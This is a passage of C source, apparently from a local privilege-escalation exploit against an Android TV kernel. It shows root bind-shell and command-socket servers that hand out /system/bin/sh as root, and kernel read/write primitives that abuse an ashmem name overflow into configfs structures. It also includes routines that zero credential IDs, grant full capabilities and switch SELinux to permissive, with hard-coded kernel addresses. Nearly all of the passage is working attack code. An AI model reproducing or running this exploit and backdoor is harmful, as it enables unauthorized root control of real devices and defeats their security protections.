        if (s >= 0)
            close(s);
        return 0;
    }
    root_listener = s;
    dprintf(2, "[root] pre-bound command socket fd=%d\n", root_listener);
    fsync(2);
    return 1;
}

static void set_root_env(void) {
    setenv("PATH",
           "/sbin:/system/sbin:/system/bin:/system/xbin:/vendor/bin:/vendor/xbin:/data/local/tmp",
           1);
    setenv("HOME", "/data/local/tmp", 1);
    setenv("USER", "root", 1);
    setenv("LOGNAME", "root", 1);
    setenv("SHELL", "/system/bin/sh", 1);
    setenv("PS1", "kara:${PWD} # ", 1);
}

static void serve_shell(int client, const int *fds, int nfds, const char *cwd) {
    pid_t p = fork();
    if (p == 0) {
        setsid();
        for (int i = 0; i < nfds && i < 3; i++)
            dup2(fds[i], i);
        for (int i = 0; i < nfds; i++)
            if (fds[i] > 2)
                close(fds[i]);
        ioctl(0, TIOCSCTTY, 0);
        set_root_env();
        if (cwd && cwd[0] == '/' && chdir(cwd) == 0)
            setenv("PWD", cwd, 1);
        else if (chdir("/") == 0)
            setenv("PWD", "/", 1);
        execl("/system/bin/sh", "sh", (char *)NULL);
        _exit(127);
    }
    for (int i = 0; i < nfds; i++)
        close(fds[i]);
    close(client);
}

static void serve_command(int client, const char *cmd, const char *cwd) {
    pid_t p = fork();
    if (p == 0) {
        dup2(client, 0);
        dup2(client, 1);
        dup2(client, 2);
        if (client > 2)
            close(client);
        set_root_env();
        if (!(cwd && cwd[0] == '/' && chdir(cwd) == 0))
            chdir("/");
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    close(client);
}

static void root_server(void) {
    int s = root_listener;
    if (s < 0)
        _exit(111);
    signal(SIGCHLD, SIG_IGN);
    for (;;) {
        int c = accept(s, NULL, NULL);
        if (c < 0)
            continue;
        char buf[4096];
        int fds[3];
        int nfds = 0;
        ssize_t n = recv_with_fds(c, buf, sizeof(buf) - 1, fds, &nfds);
        if (n <= 0) {
            close(c);
            continue;
        }
        buf[n] = 0;
        if (nfds > 0 && n >= GL_SHELL_MAGIC_LEN && !memcmp(buf, GL_SHELL_MAGIC, GL_SHELL_MAGIC_LEN)) {
            const char *cwd = (n > GL_SHELL_MAGIC_LEN && buf[GL_SHELL_MAGIC_LEN])
                                  ? buf + GL_SHELL_MAGIC_LEN
                                  : NULL;
            serve_shell(c, fds, nfds, cwd);
        } else {
            serve_command(c, buf, NULL);
        }
    }
}

static int make_bind_listener(int port) {
    int ls = socket(AF_INET, SOCK_STREAM, 0);
    if (ls < 0)
        return -1;
    int one = 1;
    setsockopt(ls, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(port);
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(ls, (struct sockaddr *)&a, sizeof(a)) != 0 || listen(ls, 4) != 0) {
        close(ls);
        return -1;
    }
    return ls;
}

static int open_pty_master(char *slave, size_t slave_len) {
    int master = posix_openpt(O_RDWR | O_NOCTTY);
    if (master < 0)
        return -1;
    if (grantpt(master) != 0 || unlockpt(master) != 0) {
        close(master);
        return -1;
    }
    if (ptsname_r(master, slave, slave_len) != 0) {
        close(master);
        return -1;
    }
    struct winsize ws;
    memset(&ws, 0, sizeof(ws));
    ws.ws_row = 24;
    ws.ws_col = 80;
    ioctl(master, TIOCSWINSZ, &ws);
    return master;
}

static void pump_pty(int sock, int master) {
    char buf[4096];
    for (;;) {
        struct pollfd p[2];
        p[0].fd = sock;
        p[0].events = POLLIN;
        p[0].revents = 0;
        p[1].fd = master;
        p[1].events = POLLIN;
        p[1].revents = 0;
        if (poll(p, 2, -1) < 0) {
            if (errno == EINTR)
                continue;
            return;
        }
        if (p[0].revents & POLLIN) {
            ssize_t n = read(sock, buf, sizeof(buf));
            if (n <= 0 || write(master, buf, (size_t)n) < 0)
                return;
        }
        if (p[1].revents & POLLIN) {
            ssize_t n = read(master, buf, sizeof(buf));
            if (n <= 0 || write(sock, buf, (size_t)n) < 0)
                return;
        }
        if ((p[0].revents | p[1].revents) & (POLLHUP | POLLERR | POLLNVAL))
            return;
    }
}

static void serve_bind_client_raw(int cs) {
    dup2(cs, 0);
    dup2(cs, 1);
    dup2(cs, 2);
    if (cs > 2)
        close(cs);
    set_root_env();
    execl("/system/bin/sh", "sh", (char *)NULL);
    _exit(127);
}

static void serve_bind_client(int cs) {
    char slave_name[128];
    int master = open_pty_master(slave_name, sizeof(slave_name));
    if (master < 0) {
        serve_bind_client_raw(cs);
        return;
    }
    signal(SIGCHLD, SIG_DFL);
    pid_t pid = fork();
    if (pid == 0) {
        setsid();
        int slave = open(slave_name, O_RDWR | O_NOCTTY);
        if (slave < 0)
            _exit(126);
        ioctl(slave, TIOCSCTTY, 0);
        dup2(slave, 0);
        dup2(slave, 1);
        dup2(slave, 2);
        if (slave > 2)
            close(slave);
        close(master);
        close(cs);
        set_root_env();
        setenv("TERM", "xterm-256color", 0);
        execl("/system/bin/sh", "sh", "-i", (char *)NULL);
        _exit(127);
    }
    if (pid > 0) {
        pump_pty(cs, master);
        kill(pid, SIGHUP);
        while (waitpid(pid, NULL, 0) < 0 && errno == EINTR) {
        }
    }
    close(master);
}

static int selinux_is_permissive(void) {
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (fd < 0)
        return 1;
    char c = '1';
    if (read(fd, &c, 1) < 0)
        c = '1';
    close(fd);
    return c == '0';
}

static void bind_shell_server(void) {
    for (int i = 0; i < 200 && !selinux_is_permissive(); i++)
        usleep(50000);
    int ls_pty = make_bind_listener(BIND_SHELL_PORT);
    int ls_lm = make_bind_listener(LM_SHELL_PORT);
    if (ls_pty < 0 && ls_lm < 0)
        return;
    signal(SIGCHLD, SIG_IGN);
    for (;;) {
        struct pollfd pf[2];
        pf[0].fd = ls_pty;
        pf[0].events = POLLIN;
        pf[0].revents = 0;
        pf[1].fd = ls_lm;
        pf[1].events = POLLIN;
        pf[1].revents = 0;
        if (poll(pf, 2, -1) <= 0)
            continue;
        for (int k = 0; k < 2; k++) {
            if (pf[k].fd < 0 || !(pf[k].revents & POLLIN))
                continue;
            int cs = accept(pf[k].fd, NULL, NULL);
            if (cs < 0)
                continue;
            int raw = (pf[k].fd == ls_lm);
            if (fork() == 0) {
                if (ls_pty >= 0)
                    close(ls_pty);
                if (ls_lm >= 0)
                    close(ls_lm);
                if (raw)
                    serve_bind_client_raw(cs);
                else
                    serve_bind_client(cs);
                _exit(0);
            }
            close(cs);
        }
    }
}

#define GL_FOPS_ERASE_MARKER_OFF 0x04u

#include "gl_reclaim.h"

/* Probe23 post-hit diagnostics: separate page allocation, generic slab,
 * misc_open, ashmem ioctl and ashmem_open, and sample thread states while a
 * step is stuck. Everything here is pre-warmed before the trigger. */
static int g_page_probe_on, g_alloc_probe_on, g_misc_probe_on;
static int g_setname_probe_on, g_drain_reclaim_on, g_stall_mon_on;
static uint8_t *g_page_probe;
static int g_main_tid;
static atomic_int g_mon_stage;
static int g_mon_fds[4][2] = {{-1, -1}, {-1, -1}, {-1, -1}, {-1, -1}};
static int g_mon_wchan_fd[4] = {-1, -1, -1, -1};
static const char *g_mon_names[4];
static int g_mon_n;
static pthread_t g_mon_thread;
static char g_sn_name[ASHMEM_NAME_LEN];
static uint8_t g_drain_buf[RECLAIM_DATA];

static int drain_reclaim_sockets(int keep) {
    if (!g_reclaim_svs)
        return 0;
    int n = 0;
    for (unsigned i = 0; i < g_reclaim_made; i++) {
        if ((int)i == keep)
            continue;
        ssize_t r = recv(g_reclaim_svs[i][1], g_drain_buf, RECLAIM_DATA, MSG_DONTWAIT);
        if (r > 0)
            n++;
    }
    return n;
}

static int mon_open_task(int i, const char *name, int tid) {
    if (i < 0 || i >= 4 || tid <= 0)
        return 0;
    char path[64];
    snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
    int stfd = open(path, O_RDONLY | O_CLOEXEC);
    snprintf(path, sizeof(path), "/proc/self/task/%d/syscall", tid);
    int scfd = open(path, O_RDONLY | O_CLOEXEC);
    if (stfd < 0 || scfd < 0) {
        if (stfd >= 0)
            close(stfd);
        if (scfd >= 0)
            close(scfd);
        return 0;
    }
    /* seq_read() allocates its 4 KiB buffer on the first read. Force that
     * allocation now so the post-hit sample only walks an existing buffer. */
    char tmp[512];
    lseek(stfd, 0, SEEK_SET);
    (void)read(stfd, tmp, sizeof(tmp));
    lseek(scfd, 0, SEEK_SET);
    (void)read(scfd, tmp, sizeof(tmp));
    lseek(stfd, 0, SEEK_SET);
    lseek(scfd, 0, SEEK_SET);
    g_mon_fds[i][0] = stfd;
    g_mon_fds[i][1] = scfd;
    snprintf(path, sizeof(path), "/proc/self/task/%d/wchan", tid);
    g_mon_wchan_fd[i] = open(path, O_RDONLY | O_CLOEXEC);
    g_mon_names[i] = name;
    return 1;
}

static void mon_read_task(int i, int round) {
    char buf[512];
    char state = '?';
    long sc = -999;
    int stfd = g_mon_fds[i][0];
    int scfd = g_mon_fds[i][1];
    if (stfd >= 0) {
        lseek(stfd, 0, SEEK_SET);
        ssize_t n = read(stfd, buf, sizeof(buf) - 1);
        if (n > 0) {
            buf[n] = 0;
            char *rp = strrchr(buf, ')');
            if (rp && rp[1] == ' ' && rp[2])
                state = rp[2];
        } else if (n < 0) {
            state = 'E';
        }
    }
    if (scfd >= 0) {
        lseek(scfd, 0, SEEK_SET);
        ssize_t n = read(scfd, buf, sizeof(buf) - 1);
        if (n > 0) {
            buf[n] = 0;
            sc = strtol(buf, NULL, 10);
        }
    }
    netlog("m mon r=%d %s st=%c sc=%ld", round, g_mon_names[i], state, sc);
    if (g_mon_wchan_fd[i] >= 0) {
        lseek(g_mon_wchan_fd[i], 0, SEEK_SET);
        ssize_t wn = read(g_mon_wchan_fd[i], buf, sizeof(buf) - 1);
        if (wn > 0) {
            buf[wn] = 0;
            netlog("m wchan r=%d %s %s", round, g_mon_names[i], buf);
        }
    }
}

static void *monitor_fn(void *unused) {
    (void)unused;
    pin_core(1);
    while (!atomic_load(&g_mon_stage))
        usleep(1000);
    int forever = getenv("GL_MON_FOREVER") != NULL;
    for (int round = 0; forever || round < 4; round++) {
        if (forever)
            usleep(500000);
        else
            usleep(round == 0 ? 150000 : (round == 1 ? 850000 : 1000000));
        /* A bare heartbeat from core 1 (main runs the syscall on core 0) proves
         * whether the whole box wedges or only the opening thread. */
        netlog("m alive r=%d", round);
        if (getenv("GL_MON_UINPUT") && round == 1) {
            /* If the hijacked ashmem open is stuck holding misc_mtx, this misc
             * open must block too. If it succeeds, main's callback already
             * returned and the wedge is elsewhere in the open path. */
            int u = open("/dev/uinput", O_RDWR | O_CLOEXEC);
            int ue = errno;
            netlog("m uinput fd=%d errno=%d", u, ue);
            if (u >= 0)
                close(u);
        }
        for (int i = 0; i < g_mon_n; i++)
            mon_read_task(i, round);
    }
    return NULL;
}

/* set_name() strcpy()s at ashmem_misc+0x0b and appends a NUL at +0x0b+len.
 * ashmem_mutex (the very lock set_name holds across that strcpy) lives at
 * +0x4c, so len>=65 overwrites the held mutex's owner and the unlock falls
 * into __mutex_unlock_slowpath with a corrupt wait_list => hard hang.
 * We only need to reach configfs_needs_read_fill (+0x2c..0x2f), so the blob
 * is exactly 0x25 (37) bytes: last field byte +0x2f, NUL at +0x30.
 * Hard cap at 64 (NUL lands at +0x4b) so a stale env value cannot wedge. */
#define GL_BLOB_SAFE_MAX 64u
#define GL_BLOB_MIN 0x25u
static size_t g_blob_len = GL_BLOB_MIN;

/* ashmem_shrinker.count_objects aliases the forged configfs mutex's
 * wait_list.prev (+0x28) and ashmem_shrinker.scan_objects aliases
 * needs_read_fill (+0x2c).  Our blob/write/read primitives necessarily put
 * scan_objects at ashmem_shrink_scan, 0 (read blob) or 1 (any configfs write
 * sets needs_read_fill=1).  do_shrink_slab() (0xc02a17b0) does
 *   blx r3 (count_objects); cmn r0,#2; cmpne r0,#0; beq ret
 * i.e. it returns immediately without ever calling scan_objects when
 * count_objects()==0.  Pointing count_objects at a self-contained ARM
 * "mov r0,#0; bx lr" stub therefore makes the whole shrinker inert no matter
 * what scan_objects holds and no matter how large lru_count is.
 *
 * LIVE address 0xc0b76948 = __get_user_1 (table c0b76814) + 0x134.  The
 * ab200715 delta over the __get_user/__put_user cluster is +284 or +288 (the
 * anchor gap c0b160f4..c0b90604 has no anchor), but 0xc0b76948 returns 0 under
 * BOTH: at +284 it is exactly the `mov r0,#0; bx lr` stub (table c0b7682c);
 * at +288 it starts one word earlier on a harmless `ldrb r2,[r0]` (r0 is the
 * valid shrink_control*) that falls through into the same stub.  Override with
 * GL_COUNT_OBJ.  See HANDOVER (2026-11-30). */
static uint32_t g_count_obj = 0xc0b76948u;
/* Belt-and-braces: re-issue the write blob immediately after each configfs
 * write so ashmem_shrinker.scan_objects is valid again before any schedule
 * point (see below).  Default on; GL_NO_REARM disables. */
static int g_rearm_after_write = 1;
/* GL_SS_TRACE: netlog before/after every SET_NAME inside set_ashmem_blob() so a
 * wedge at the first post-hit blob write says exactly which of the ~17 ioctls
 * it died in (the initial no-zero SET_NAME vs the zeroing loop). */
static int g_ss_trace = 0;

static void blob_u32(uint8_t *blob, unsigned object_off, uint32_t value) {
    memcpy(blob + object_off - ASHMEM_NAME_PREFIX_LEN, &value, sizeof(value));
}

static int set_name_no_zeros(int fd, const uint8_t *blob, size_t len) {
    char name[ASHMEM_NAME_LEN];
    memset(name, 'A', sizeof(name));
    for (size_t i = 0; i < len; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[len] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_name_zero_at(int fd, const uint8_t *blob, size_t pos) {
    char name[ASHMEM_NAME_LEN];
    memset(name, 'A', sizeof(name));
    for (size_t i = 0; i < pos; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[pos] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_ashmem_blob(int fd, const uint8_t *blob, size_t len) {
    if (!g_fast) {
        dprintf(2, "[blob] enter fd=%d len=%zu first=%02x%02x%02x%02x\n", fd, len,
                blob[0], blob[1], blob[2], blob[3]);
        fsync(2);
    }
    g_blob_step = 1000; /* in flight: initial no-zero SET_NAME */
    g_krw_step = 10;
    if (g_ss_trace)
        netlog("ss pre-nz fd=%d len=%zu", fd, len);
    int rc = set_name_no_zeros(fd, blob, len);
    g_blob_step = 2000; /* initial write done; zeroing loop next */
    g_krw_step = 11;
    if (g_ss_trace)
        netlog("ss nz rc=%d errno=%d", rc, errno);
    if (!g_fast) {
        dprintf(2, "[blob] initial rc=%d errno=%d\n", rc, errno);
        fsync(2);
    }
    if (rc) {
        dprintf(2, "[-] ASHMEM_SET_NAME initial len=%zu errno=%d\n", len, errno);
        return -1;
    }
    unsigned zcount = 0;
    for (size_t i = len; i > 0; i--) {
        if (!blob[i - 1]) {
            zcount++;
            g_blob_step = 2000 + (int)(i - 1);
            g_krw_step = 100 + (int)(i - 1);
            if (g_ss_trace)
                netlog("ss z pre pos=%zu", i - 1);
            rc = set_name_zero_at(fd, blob, i - 1);
            g_krw_step = 200 + (int)(i - 1);
            if (g_ss_trace)
                netlog("ss z pos=%zu rc=%d errno=%d", i - 1, rc, errno);
            if (!g_fast) {
                dprintf(2, "[blob] zero pos=%zu rc=%d errno=%d\n", i - 1, rc, errno);
                fsync(2);
            }
            if (rc) {
                dprintf(2, "[-] ASHMEM_SET_NAME zero pos=%zu errno=%d\n", i - 1, errno);
                return -1;
            }
        }
    }
    if (g_ss_trace)
        netlog("ss done zeros=%u errno=%d", zcount, errno);
    if (!g_fast) {
        dprintf(2, "[blob] done zeros=%u\n", zcount);
        fsync(2);
    }
    return 0;
}

static void forge_unlocked_mutex(uint8_t *blob) {
    unsigned m = g_profile.configfs_mutex_off;
    memset(blob + m - ASHMEM_NAME_PREFIX_LEN, 0, 0x18);
}

/* The blob unavoidably overlaps two live miscdevice fields:
 *   +0x0b is the top byte of ashmem_misc.fops.  If it changes, the next
 *         open("/dev/ashmem") resolves a bogus fops and dies.
 *   +0x0c is ashmem_misc.list.next, followed by misc_open() for every other
 *         misc device.  Point it back at misc_list so the walk terminates.
 * (+0x10 is both configfs_buffer.page and list.prev; misc_list walks only use
 *  ->next, so clobbering ->prev is harmless.) */
static void init_blob(uint8_t *blob) {
    memset(blob, 0x41, 96);
    /* +0x0b is the top byte of ashmem_misc.fops. While the hijack is live it
     * must match the fake page; once we have restored the global pointer it
     * must match the real ashmem_fops, otherwise every later SET_NAME would
     * corrupt the restored pointer's high byte. */
    uint32_t fops_for_top = g_global_fops_restored ? ASHMEM_FOPS : g_fake_fops;
    blob[0] = (uint8_t)(fops_for_top ? (fops_for_top >> 24) : 0xc0u);
    uint32_t misc_list = 0xc1179968u; /* dmisc_list */
    memcpy(blob + 1, &misc_list, sizeof(misc_list));
    forge_unlocked_mutex(blob);
    /* +0x28 is ashmem_shrinker.count_objects (aliased onto the mutex's
     * wait_list.prev).  Leaving it NULL would fault in do_shrink_slab()
     * before it ever consults the count, and the real ashmem_shrink_count
     * makes the shrinker run while +0x2c (scan_objects) is 0 (read blob) or 1
     * (any configfs write sets needs_read_fill=1) -> it calls address 0/1 and
     * hard-locks the box.  A "return 0" stub makes do_shrink_slab() bail
     * before scan_objects is ever reached. */
    uint32_t count_objects = g_count_obj;
    memcpy(blob + 0x28 - ASHMEM_NAME_PREFIX_LEN, &count_objects, sizeof(count_objects));
    /* +0x2c is ashmem_shrinker.scan_objects (aliased onto needs_read_fill).
     * The READ blob must clear it to 0, but a cleared scan_objects while
     * lru_count is still non-zero NULL-derefs do_shrink_slab and wedges the
     * box (hold38: dies at the first SET_NAME after a stable open).  So the
     * default blob (used by the WRITE primitives) keeps the real scan
     * function; callers that read override +0x2c to 0 only AFTER lru_count
     * has been zeroed. */
    uint32_t scan_objects = 0xc085c180u; /* ashmem_shrink_scan, table c085c0ec + 0x94 */
    memcpy(blob + 0x2c - ASHMEM_NAME_PREFIX_LEN, &scan_objects, sizeof(scan_objects));
}

static uint32_t g_krw_pos;

/* Persistent fault sources for the write primitives (mapped before the
 * trigger, so the hot path never asks the wedged allocator for a VMA). */
static uint8_t *g_fault_buf;
static size_t g_fault_page;
static uint8_t *g_zero_fault;

static ssize_t kernel_write_once(int fd, uint32_t target, const void *data, size_t len) {
    (void)data; /* callers only ever zero-fill; the source faults on byte 0 */
    uint8_t blob[96];
    init_blob(blob);

    blob_u32(blob, g_profile.configfs_page_off, target - 1);
    if (set_ashmem_blob(fd, blob, g_blob_len))
        return -1;

    long page_size = (long)g_fault_page;
    if (page_size <= 0 || len + 1 >= (size_t)page_size || !g_zero_fault) {
        errno = EINVAL;
        return -1;
    }
    errno = 0;
    ssize_t ret = write(fd, g_zero_fault, len + 1);
    int saved_errno = errno;
    if (g_rearm_after_write)
        set_ashmem_blob(fd, blob, g_blob_len);
    if (ret < 0 && saved_errno == EFAULT)
        return (ssize_t)len;
    errno = saved_errno;
    return ret;
}

/* configfs_read_file() -> simple_read_from_buffer() stops as soon as
 * *ppos >= available, and available is [ashmem_misc+0x00] = misc.minor =
 * 0xff.  A plain read() advances file->f_pos across calls, so the second
 * 255 bytes on a fd can never be read.  pread() passes an explicit local
 * position (ksys_pread64 -> vfs_read(&local_pos)), leaving f_pos alone, so
 * we always read at pos 0 and chunk into <=255-byte pieces, moving the
 * blob's page pointer forward instead. */
#define GL_READ_CHUNK 0xffu

static ssize_t kernel_read_once(int fd, uint32_t target, void *data, size_t len) {
    size_t done = 0;
    while (done < len) {
        size_t chunk = len - done;
        if (chunk > GL_READ_CHUNK)
            chunk = GL_READ_CHUNK;

        uint8_t blob[96];
        init_blob(blob);
        blob_u32(blob, g_profile.configfs_page_off, target + (uint32_t)done);
        blob_u32(blob, g_profile.configfs_needs_read_fill_off, 0);
        if (g_krw_trace && !done)
            netlog("kw setname enter fpos=%u", g_krw_pos);
        g_hot_stage = 60;
        if (set_ashmem_blob(fd, blob, g_blob_len))
            return -1;
        g_hot_stage = 61;
        if (g_krw_trace && !done)
            netlog("kw setname done fpos=%u", g_krw_pos);
        if (!g_fast && !done) {
            dprintf(2, "[diag] blob ready target=%08x len=%zu\n", target, len);
            fsync(2);
        }
        if (getenv("GL_NO_READ"))
            return (ssize_t)len;

        errno = 0;
        g_hot_stage = 62;
        ssize_t ret = pread(fd, (uint8_t *)data + done, chunk, 0);
        g_hot_stage = 63;
        int diag_errno = errno;
        if (g_krw_trace && !done)
            netlog("kw pread done ret=%zd errno=%d", ret, diag_errno);
        if (!g_fast) {
            dprintf(2, "[diag] pread target=%08x+%zu ret=%zd errno=%d\n", target, done, ret,
                    diag_errno);
            fsync(2);
        }
        if (ret <= 0)
            return done ? (ssize_t)done : ret;
        done += (size_t)ret;
        /* short reads are expected: available = misc.minor (62 on this
         * device) clamps every pread, so just move the page pointer on. */
    }
    return (ssize_t)done;
}

static int kernel_zero_credential_ids(int fd, uint32_t cred) {
    uint8_t zeros[0x1e] = {0};
    return kernel_write_once(fd, cred + 0x05, zeros, sizeof(zeros)) == (ssize_t)sizeof(zeros);
}

static int kernel_clear_securebits(int fd, uint32_t cred) {
    uint8_t zeros[2] = {0};
    return kernel_write_once(fd, cred + 0x25, zeros, sizeof(zeros)) == (ssize_t)sizeof(zeros);
}

static int kernel_read_u32(int fd, uint32_t target, uint32_t *value);

/* Allocate the persistent fault sources once, before the race. */
static int init_fault_buffer(void) {
    long ps = sysconf(_SC_PAGESIZE);
    if (ps <= 0)
        return 0;
    uint8_t *p = mmap(NULL, (size_t)ps * 2, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED)
        return 0;
    if (mprotect(p, (size_t)ps, PROT_READ | PROT_WRITE)) {
        munmap(p, (size_t)ps * 2);
        return 0;
    }
    uint8_t *z = mmap(NULL, (size_t)ps, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (z == MAP_FAILED) {
        munmap(p, (size_t)ps * 2);
        return 0;
    }
    g_fault_buf = p;
    g_fault_page = (size_t)ps;
    g_zero_fault = z;
    return 1;
}

static ssize_t kernel_write_data(int fd, uint32_t target, const void *data, size_t len) {
    uint8_t blob[96];
    init_blob(blob);
    blob_u32(blob, g_profile.configfs_page_off, target);
    int snapshot = errno;
    g_krw_step = 1;
    if (g_krw_trace)
        netlog("kwd sn enter t=%08x", target);
    /* Lock-free dispatch probe: ASHMEM_GET_SIZE is a plain `ldr [asma+0x118]`
     * (ashmem_ioctl+0x124), no ashmem_mutex, no allocation, no user copy.  If
     * this returns, the fake-fops dispatch + private_data=&ashmem_misc are
     * sound and any freeze is inside set_name()/strcpy; if this wedges, the
     * hijacked f_op path itself is broken. */
    if (g_krw_trace) {
        errno = 0;
        g_krw_step = 2;
        long gz0 = ioctl(fd, ASHMEM_GET_SIZE, 0);
        g_krw_step = 3;
        netlog("kwd gsz0=%ld errno=%d", gz0, errno);
        step_hold("GL_GSZ_HOLD_US", 30, "gsz");
        g_krw_step = 4;
    }
    errno = 0;
    g_hot_stage = 40;
    g_krw_step = 5;
    if (set_ashmem_blob(fd, blob, g_blob_len)) {
        if (g_krw_trace)
            netlog("kwd sn fail errno=%d", errno);
        return -1;
    }
    g_krw_step = 6;
    g_hot_stage = 41;
    if (g_krw_trace)
        netlog("kwd sn ok");
    errno = snapshot;
    step_hold("GL_SN_HOLD_US", 31, "sn");
    g_krw_step = 6;

    long page_size = (long)g_fault_page;
    if (page_size <= 0 || len == 0 || len + 1 >= (size_t)page_size || !g_fault_buf) {
        errno = EINVAL;
        return -1;
    }
    uint8_t *src = g_fault_buf + (size_t)page_size - len;
    memcpy(src, data, len);
    errno = 0;
    g_hot_stage = 50;
    g_krw_step = 7;
    ssize_t ret = write(fd, src, len + 1);
    g_krw_step = 8;
    g_hot_stage = 51;
    int saved_errno = errno;
    /* The write stored needs_read_fill=1 at ashmem_misc+0x2c, i.e. it set
     * ashmem_shrinker.scan_objects=1 while lru_count may be >0.  Re-issue the
     * (write) blob at once so scan_objects is valid again before any later
     * schedule point; only then log (netlog itself is a syscall). */
    if (g_rearm_after_write)
        set_ashmem_blob(fd, blob, g_blob_len);
    if (g_krw_trace)
        netlog("kwd wr ret=%zd errno=%d", ret, saved_errno);
    step_hold("GL_WR_HOLD_US", 32, "wr");
    if (ret < 0 && saved_errno == EFAULT)
        return (ssize_t)len;
    errno = saved_errno;
    return ret;
}

static int kernel_grant_full_caps(int fd, uint32_t cred) {
    static const uint32_t full[2] = {0xffffffffu, 0x0000003fu};
    return kernel_write_data(fd, cred + g_profile.cred_cap_permitted_off, full, sizeof(full)) ==
               (ssize_t)sizeof(full) &&
           kernel_write_data(fd, cred + g_profile.cred_cap_effective_off, full, sizeof(full)) ==
               (ssize_t)sizeof(full) &&
           kernel_write_data(fd, cred + g_profile.cred_cap_bset_off, full, sizeof(full)) ==
               (ssize_t)sizeof(full);
}

static int kernel_read_u32(int fd, uint32_t target, uint32_t *value);
static int kernel_ptr(uint32_t p);

#define GL_STATUS_BIAS 0x1000000u
#define GL_STATUS_SCAN_PAGES 8192

static int gl_status_page_va(int fd, uint32_t *out) {
    uint32_t page = 0, mem_map = 0, pfnoff = 0;
    if (!kernel_read_u32(fd, g_profile.selinux_status_page, &page) || !kernel_ptr(page) ||
        !kernel_read_u32(fd, g_profile.mem_map, &mem_map) || !kernel_ptr(mem_map) ||
        !kernel_read_u32(fd, g_profile.pfn_offset, &pfnoff))
        return 0;
    *out = ((pfnoff + (page - mem_map) / g_profile.page_struct_size) << 12) -
           g_profile.lowmem_va_sub;
    return 1;
}

static int kernel_set_permissive(int fd, uint32_t task) {
    (void)task;
    uint32_t before = 1, after = 1;
    kernel_read_u32(fd, g_profile.selinux_enforcing, &before);

    uint32_t uver = 0, uenf = 1, upol = 0, udeny = 0;
    int sfd = open("/sys/fs/selinux/status", O_RDONLY | O_CLOEXEC);
    if (sfd >= 0) {
        long pgsz = sysconf(_SC_PAGESIZE);
        volatile uint32_t *ust = mmap(NULL, (size_t)pgsz, PROT_READ, MAP_SHARED, sfd, 0);
        if (ust != MAP_FAILED) {
            uver = ust[0];
            uenf = ust[2];
            upol = ust[3];
            udeny = ust[4];
            munmap((void *)ust, (size_t)pgsz);
        }
        close(sfd);
    }

    uint32_t base = 0, kva = 0;
    int ok = 0;
    if (uver == 1 && gl_status_page_va(fd, &base) && kernel_ptr(base)) {
        uint32_t bpage = (base + GL_STATUS_BIAS) & ~0xfffu;
        for (int d = 0; d <= GL_STATUS_SCAN_PAGES && !ok; d++) {
            uint32_t cand[2];
            int nc = 0;
            cand[nc++] = bpage + (uint32_t)d * 0x1000u;
            if (d)
                cand[nc++] = bpage - (uint32_t)d * 0x1000u;
            for (int i = 0; i < nc && !ok; i++) {
                uint32_t c = cand[i], a0 = 0, a2 = 0, a3 = 0, a4 = 0, a5 = 0;
                if (kernel_ptr(c) && kernel_read_u32(fd, c, &a0) && a0 == 1 &&
                    kernel_read_u32(fd, c + 8, &a2) && a2 == uenf && kernel_read_u32(fd, c + 12, &a3) &&
                    a3 == upol && kernel_read_u32(fd, c + 16, &a4) && a4 == udeny &&
                    kernel_read_u32(fd, c + 20, &a5) && a5 == 0) {
                    kva = c;
                    ok = 1;
                }
            }
        }
    }
    netlog("[perm] status base=%08x kva=%08x ok=%d uver=%u uenf=%u upol=%u udeny=%u", base, kva,
           ok, uver, uenf, upol, udeny);

    if (ok) {
        uint32_t seq = 0;
        kernel_read_u32(fd, kva + 4, &seq);
        uint32_t s1 = seq + 1, s2 = seq + 2, zero32 = 0;
        kernel_write_data(fd, kva + 4, &s1, 4);
        kernel_write_data(fd, kva + 8, &zero32, 4);
        kernel_write_data(fd, kva + 4, &s2, 4);
    }

    /* g_profile.selinux_enforcing is the address of `struct selinux_state`
     * (not the enforcing bool). This kernel has CONFIG_SECURITY_SELINUX_DISABLE
     * unset and CONFIG_SECURITY_SELINUX_DEVELOP=y, so the layout is:
     *   +0 bool enforcing     <-- must become 0
     *   +1 bool checkreqprot   <-- already 0; safe to rewrite
     *   +2 bool initialized   <-- MUST STAY 1: clearing it breaks EVERY
     *                              SID->context lookup (EINVAL): binder
     *                              transactions fail, zygote/org.droidtv crash,
     *                              and init's zygote onrestart does
     *                              `write /sys/power/state on` -> the TV
     *                              reboots. That was the post-root reset.
     *
     * kernel_write_once() semantics (see configfs_write_file): it sets the
     * blob's page pointer to (target-1) and issues write(..., len+1); on the
     * forced fault configfs does memset(page, 0, count) with count=len+1, so
     * it zeroes target-1 .. target+len-1.  Passing target=+0 would therefore
     * also zero +(-1) = the top byte of `avc_callbacks` (the symbol directly
     * before selinux_state).  Instead pass target=+1 with len=1: that zeroes
     * +0 and +1 only, never the neighbour and never `initialized`. */
    /* LIVE LAYOUT, MEASURED ON THIS DEVICE (probe74 hit, boot 102a0359):
     *   kernel_read_once(fd, selinux_enforcing, st, 4) returns the bytes at
     *   selinux_enforcing-1 .. selinux_enforcing+2 (the read path sits one byte
     *   behind the write path), so a healthy box reads exactly
     *       00 01 00 01
     *   = [ +(-1) hi byte of avc_callbacks = 00 ]
     *     [ +0 enforcing = 01 ] [ +1 checkreqprot = 00 ] [ +2 initialized = 01 ]
     *   Cross-checks on that same boot: /sys/fs/selinux/enforce reads 1 and
     *   /sys/fs/selinux/checkreqprot reads 0. And probe71, which zeroed
     *   +0..+2, reset the TV exactly as a cleared `initialized` at +2 predicts.
     *
     * So probe74's guard (`st[2] != 1 -> refuse`) was wrong: st[2] is
     * checkreqprot (== 0), the guard refused every time, and the write never
     * ran. `initialized` is +2 and must stay 1.
     *
     * Safe write: kernel_write_once(+1, len=1) zeroes +0..+1 = enforcing +
